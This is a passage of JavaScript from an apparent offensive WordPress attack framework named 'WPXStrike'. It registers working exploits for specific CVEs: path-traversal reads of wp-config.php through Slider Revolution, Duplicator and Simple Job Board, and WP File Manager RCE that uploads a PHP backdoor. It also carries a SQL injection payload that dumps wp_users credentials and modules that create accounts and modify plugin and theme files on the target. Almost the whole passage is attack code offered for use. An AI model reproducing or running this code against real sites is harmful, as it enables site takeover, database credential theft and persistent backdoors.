//              var payload = "1' UNION SELECT user_login,user_pass FROM wp_users-- -";
//              return ctx.post(ctx.target + "wp-admin/admin-ajax.php",
//                  "action=my_plugin_query&_wpnonce=" + encodeURIComponent(nonce) +
//                  "&search=" + encodeURIComponent(payload)).then(function (r2) {
//                  var ok = /admin/.test(r2.text);
//                  ctx.log("custom-exploit", ok,
//                      ctx.cve + " - " + ctx.name + (ok ? " -> SQLi confirmed" : " -> no result"),
//                      ok ? { cve: ctx.cve, exploit: ctx.id, preview: r2.text.slice(0, 200) } : null);
//                  return ok;
//              });
//          });
//      }
//  });
// ---------------------------------------------------------------------------

var EXPLOITS = [];
var EXPLOITS_BY_ID = {};

// Normalize, validate and register an exploit definition.
// Returns the normalized entry (or null when the definition is invalid).
function registerExploit(entry) {
    if (!entry || !entry.id) {
        if (window.console) console.warn("WPXStrike: registerExploit() requires an id");
        return null;
    }
    var ex = {
        id: entry.id,
        cve: entry.cve || entry.id,
        name: entry.name || entry.id,
        type: entry.type || "custom",
        url: entry.url || null,
        traversals: entry.traversals || ["../", "../../../", "../../../../"],
        verify: entry.verify || null,
        needsPost: !!entry.needsPost,
        postType: entry.postType || null,
        connector: entry.connector || null,
        filesDir: entry.filesDir || null,
        run: entry.run || null
    };
    if (ex.type === "file-read" && !ex.url) {
        if (window.console) console.warn("WPXStrike: exploit '" + ex.id + "' needs url (file-read)");
        return null;
    }
    if (ex.type === "rce" && (!ex.connector || !ex.filesDir)) {
        if (window.console) console.warn("WPXStrike: exploit '" + ex.id + "' needs connector + filesDir (rce)");
        return null;
    }
    if (ex.type === "custom" && !ex.run) {
        if (window.console) console.warn("WPXStrike: exploit '" + ex.id + "' needs run(ctx) (custom)");
        return null;
    }
    EXPLOITS.push(ex);
    EXPLOITS_BY_ID[ex.id] = ex;
    EXPLOITS_BY_ID[ex.cve.toLowerCase()] = ex;
    return ex;
}

// ------------------------- Built-in registry -------------------------------

registerExploit({
    id: "cve-2014-9734",
    cve: "CVE-2014-9734",
    name: "Slider Revolution < 4.2 unauthenticated LFI (revslider_show_image)",
    type: "file-read",
    // pathImages = wp-content dir, so img=../wp-config.php reaches the WP root.
    traversals: ["../"],
    url: "{target}wp-admin/admin-ajax.php?action=revslider_show_image&img={traversal}{file}"
});

registerExploit({
    id: "cve-2020-11738",
    cve: "CVE-2020-11738",
    name: "Duplicator <= 1.3.26 unauthenticated file disclosure (duplicator_download)",
    type: "file-read",
    // SSDIR = <root>/wp-snapshots -> one "../" reaches the WP root.
    traversals: ["../", "../../../../../../"],
    url: "{target}wp-admin/admin-ajax.php?action=duplicator_download&file={traversal}{file}"
});

registerExploit({
    id: "cve-2020-35749",
    cve: "CVE-2020-35749",
    name: "Simple Job Board <= 2.9.3 authenticated LFI (sjb_file)",
    type: "file-read",
    needsPost: true,
    postType: "jobpost_applicants",
    // attachments_meta base_dir = wp-content/uploads/<...> -> 3-4 levels to the WP root.
    traversals: ["../../../", "../../../../", "../../../../../../"],
    url: "{target}?post={postId}&sjb_file={traversal}{file}"
});

registerExploit({
    id: "cve-2020-25213",
    cve: "CVE-2020-25213",
    name: "WP File Manager 6.0-6.8 unauthenticated RCE (elFinder connector)",
    type: "rce",
    connector: "wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php",
    filesDir: "wp-content/plugins/wp-file-manager/lib/files/"
});

// A read "verifies" when the response looks like a real config / PHP file
// (default ExploitFile is wp-config.php; set CONFIG.ExploitFile to override).
function fileReadVerifies(text) {
    if (!text || !text.length) return false;
    return /DB_PASSWORD|DB_NAME|DB_USER|DB_HOST|<\?php|define\s*\(|AUTH_KEY|NONCE_KEY|root:|BEGIN [A-Z ]*PRIVATE KEY/.test(text);
}

// Best-effort: find the first post of a plugin post type (e.g. jobpost_applicants)
// from its admin list page.
function findPluginPost(postType) {
    return httpGet(TARGET + "wp-admin/edit.php?post_type=" + encodeURIComponent(postType)).then(function (r) {
        var m = r.text.match(/post=(\d+)[^"']*action=edit/);
        return m ? m[1] : null;
    }).catch(function () { return null; });
}

// Build the request URL for an exploit. Supports string templates with the
// placeholders {target} {file} {postId} {traversal} or a custom function.
function resolveUrl(ex, file, postId, traversal) {
    if (typeof ex.url === "function") return ex.url(TARGET, file, postId, traversal);
    if (typeof ex.url === "string") {
        return ex.url
            .replace(/\{target\}/g, TARGET)
            .replace(/\{postId\}/g, postId || "")
            .replace(/\{traversal\}/g, encodeURIComponent(traversal))
            .replace(/\{file\}/g, encodeURIComponent(file));
    }
    return null;
}

function runFileReadExploit(ex) {
    var file = CONFIG.ExploitFile || "wp-config.php";
    var verify = ex.verify || fileReadVerifies;
    var tryRead = function (postId) {
        var run = function (idx) {
            if (idx >= ex.traversals.length) {
                logStage("custom-exploit", false, ex.cve + " - " + ex.name + " - could not read " + file);
                return Promise.resolve(false);
            }
            var url = resolveUrl(ex, file, postId, ex.traversals[idx]);
            if (!url) {
                logStage("custom-exploit", false, ex.cve + " - " + ex.name + " - invalid url");
                return Promise.resolve(false);
            }
            return httpGet(url).then(function (r) {
                if (verify(r.text)) {
                    logStage("custom-exploit", true,
                        ex.cve + " - " + ex.name + " -> read " + file + " (" + r.text.length + " bytes)", {
                            cve: ex.cve, exploit: ex.id, file: file, size: r.text.length,
                            preview: r.text.replace(/\s+/g, " ").slice(0, 200)
                        });
                    return true;
                }
                return run(idx + 1);
            }).catch(function () { return run(idx + 1); });
        };
        return run(0);
    };
    if (ex.needsPost) {
        return findPluginPost(ex.postType).then(function (postId) {
            if (!postId) {
                logStage("custom-exploit", false, ex.cve + " - " + ex.name + " - no " + ex.postType + " post found");
                return false;
            }
            return tryRead(postId);
        });
    }
    return tryRead(null);
}

function runRceExploit(ex) {
    var connector = TARGET + ex.connector;
    var filesUrl = TARGET + ex.filesDir;
    var name = (CONFIG.PayloadPrefix || randomString(3)) + "_" + randomString(8) + ".php";
    var rootHash = "l1_Lw";                 // elFinder hash of the volume root (lib/files/)
    var fileHash = "l1_" + b64(name);
    var payload = "<?php\n" + payloadPHP().replace(/^\n/, "");
    return httpGet(connector + "?cmd=open&target=" + rootHash).then(function (r) {
        var reachable = r.status !== 404 && r.text.length > 0 && /"cwd"|"api"|"files"/.test(r.text);
        if (!reachable) {
            logStage("custom-exploit", false, ex.cve + " - " + ex.name + " - connector not reachable");
            return false;
        }
        var fd = new FormData();
        fd.append("upload[]", new Blob([utf8Bytes(payload)], { type: "application/x-php" }), name);
        return httpUpload(connector + "?cmd=upload&target=" + rootHash, fd).then(function (r2) {
            var dropped = r2.text.indexOf('"' + name + '"') !== -1;
            if (!dropped) {
                // Fallback: create the file, then write its content into it.
                return httpGet(connector + "?cmd=mkfile&name=" + encodeURIComponent(name) + "&target=" + rootHash).then(function () {
                    return httpPost(connector + "?cmd=put&target=" + fileHash, "content=" + encodeURIComponent(payload)).then(function (r3) {
                        return r3.text.indexOf('"' + name + '"') !== -1 || /"changed"/.test(r3.text);
                    });
                });
            }
            return true;
        }).then(function (dropped) {
            if (!dropped) {
                logStage("custom-exploit", false, ex.cve + " - " + ex.name + " - payload upload failed");
                return false;
            }
            var fileUrl = filesUrl + name;
            logStage("custom-exploit", true, ex.cve + " - " + ex.name + " - payload dropped: " + fileUrl);
            return verifyBackdoor(fileUrl).then(function (bd) {
                if (!bd) return false;
                if (!CONFIG.Cleanup) return true;
                return httpPost(connector + "?cmd=rm", "targets[]=" + encodeURIComponent(fileHash)).then(function (r4) {
                    var ok = /"removed"/.test(r4.text);
                    logStage("cleanup-custom-exploit", ok, ok ? "Removed payload: " + name : "Could not remove payload: " + r4.text.slice(0, 200));
                    return ok;
                });
            });
        });
    }).catch(function (e) {
        logStage("custom-exploit", false, ex.cve + " - " + ex.name + " failed: " + e.message);
        return false;
    });
}

// "custom" exploits get full control: run(ctx) may use the shared helpers
// (get/post/upload/b64/payloadPHP/verifyBackdoor) and must resolve true/false.
function runCustomExploit(ex) {
    var ctx = {
        id: ex.id, cve: ex.cve, name: ex.name,
        target: TARGET,
        file: CONFIG.ExploitFile || "wp-config.php",
        log: logStage,
        get: httpGet, post: httpPost, upload: httpUpload,
        b64: b64, randomString: randomString,
        payloadPHP: payloadPHP, verifyBackdoor: verifyBackdoor,
        CONFIG: CONFIG
    };
    try {
        return Promise.resolve(ex.run(ctx)).catch(function (e) {
            logStage("custom-exploit", false, ex.cve + " - " + ex.name + " failed: " + e.message);
            return false;
        });
    } catch (e) {
        logStage("custom-exploit", false, ex.cve + " - " + ex.name + " failed: " + e.message);
        return Promise.resolve(false);
    }
}

function runExploit(ex) {
    if (ex.type === "file-read") return runFileReadExploit(ex);
    if (ex.type === "rce") return runRceExploit(ex);
    if (ex.type === "custom") return runCustomExploit(ex);
    logStage("custom-exploit", false, "Unknown exploit type: " + ex.type);
    return Promise.resolve(false);
}

function runCustomExploits() {
    var wanted = (CONFIG.Exploit || "").toLowerCase();
    var list;
    if (wanted) {
        list = EXPLOITS_BY_ID[wanted] ? [EXPLOITS_BY_ID[wanted]] : [];
    } else {
        list = EXPLOITS.slice();
    }
    if (!list.length) {
        logStage("custom-exploit", false, "Unknown exploit filter: " + CONFIG.Exploit);
        return Promise.resolve(false);
    }
    logStage("custom-exploit", true, "Running " + list.length + " custom exploit(s)" + (wanted ? " (filter: " + wanted + ")" : ""));
    var okAny = false;
    var chain = Promise.resolve();
    list.forEach(function (ex) {
        chain = chain.then(function () {
            return runExploit(ex).then(function (ok) { if (ok) okAny = true; });
        });
    });
    return chain.then(function () {
        logStage("custom-exploit-done", okAny, okAny ? "Custom exploit(s) succeeded" : "No custom exploit succeeded");
        return okAny;
    });
}

// ************************************ ~% Helpers ~% ************************************ //

function findPluginRow(html, folder) {
    var rows = html.split("<tr");
    for (var i = 0; i < rows.length; i++) {
        if (rows[i].indexOf(folder) !== -1) return rows[i];
    }
    return null;
}

function extractLink(html, action) {
    var m = html.match(new RegExp("href=['\"]([^'\"]*" + action + "[^'\"]*)['\"]"));
    return m ? m[1].replace(/&amp;/g, "&").replace(/&#0?38;/g, "&") : null;
}

function absAdmin(url) {
    return /^https?:/.test(url) ? url : TARGET + "wp-admin/" + url;
}

// ************************************ ~% Dispatch ~% ************************************ //

function defaultTargets(version) {
    var major = parseInt(version, 10) || 0;
    var isAll = CONFIG.Module === "All";
    if ((CONFIG.Module === "EditTheme" || isAll) && !CONFIG.Theme) {
        CONFIG.Theme = major >= 7 ? "twentytwentyfive"
            : major >= 6 ? "twentytwentythree"
            : major >= 5 ? "twentytwentyone"
            : "twentyseventeen";
    }
    if ((CONFIG.Module === "EditPlugin" || isAll) && !CONFIG.Plugin) CONFIG.Plugin = "hello.php";
    if (!isAll && (CONFIG.Module === "EditPlugin" || CONFIG.Module === "EditTheme") && !CONFIG.File) {
        CONFIG.File = (CONFIG.Module === "EditTheme" && major >= 5) ? "patterns/hidden-404.php" : "hello.php";
    }
}


function runSingleModule(name) {
    switch (name) {
        case "CreateAccount":
            return runCreateAccount().then(function (ok) {
                return ok && CONFIG.Cleanup ? cleanupCreateAccount() : ok;
            });
        case "UploadPlugin":
            return runUploadPlugin().then(function (ok) {
                if (!ok) return false;
                return CONFIG.Cleanup && uploadedPlugin ? cleanupUploadPlugin(uploadedPlugin) : true;
            });
        case "EditPlugin":
            return runEditModule("plugin");
        case "EditTheme":
            return runEditModule("theme");
        case "Custom_Exploits":
            return runCustomExploits();
        default:
            logStage("module", false, "Unknown module: " + name);
            return Promise.resolve(false);
    }
}

function WPXStrike() {
    Promise.all([detectVersion(), getCurrentUser()]).then(function (results) {
        var version = results[0];
        RESULT.version = version;
        RESULT.user = results[1];
        logStage("version", true, "WordPress " + version + " detected");
        logStage("user", !!RESULT.user.Username,
            "Session user: " + (RESULT.user.Username || "unknown") +
            (RESULT.user.Email ? " <" + RESULT.user.Email + ">" : ""),
            RESULT.user);
        defaultTargets(version);

        var ALL_MODULES = ["CreateAccount", "UploadPlugin", "EditPlugin", "EditTheme", "Custom_Exploits"];
        var flow;
        if (CONFIG.Module === "All") {
            flow = ALL_MODULES.reduce(function (chain, m) {
                return chain.then(function (okAll) {
                    return runSingleModule(m).then(function (ok) {
                        logStage("module-all", ok, m + (ok ? " succeeded" : " failed"));
                        return okAll && ok;
                    });
                });
            }, Promise.resolve(true));
        } else {
            flow = runSingleModule(CONFIG.Module);
        }

        flow.then(function (ok) {
            RESULT.result = ok ? "success" : "error";
            RESULT.finished = new Date().toUTCString();
            logStage("done", ok, ok ? "Module completed successfully" : "Module finished with errors");
        });
    });
}

WPXStrike();
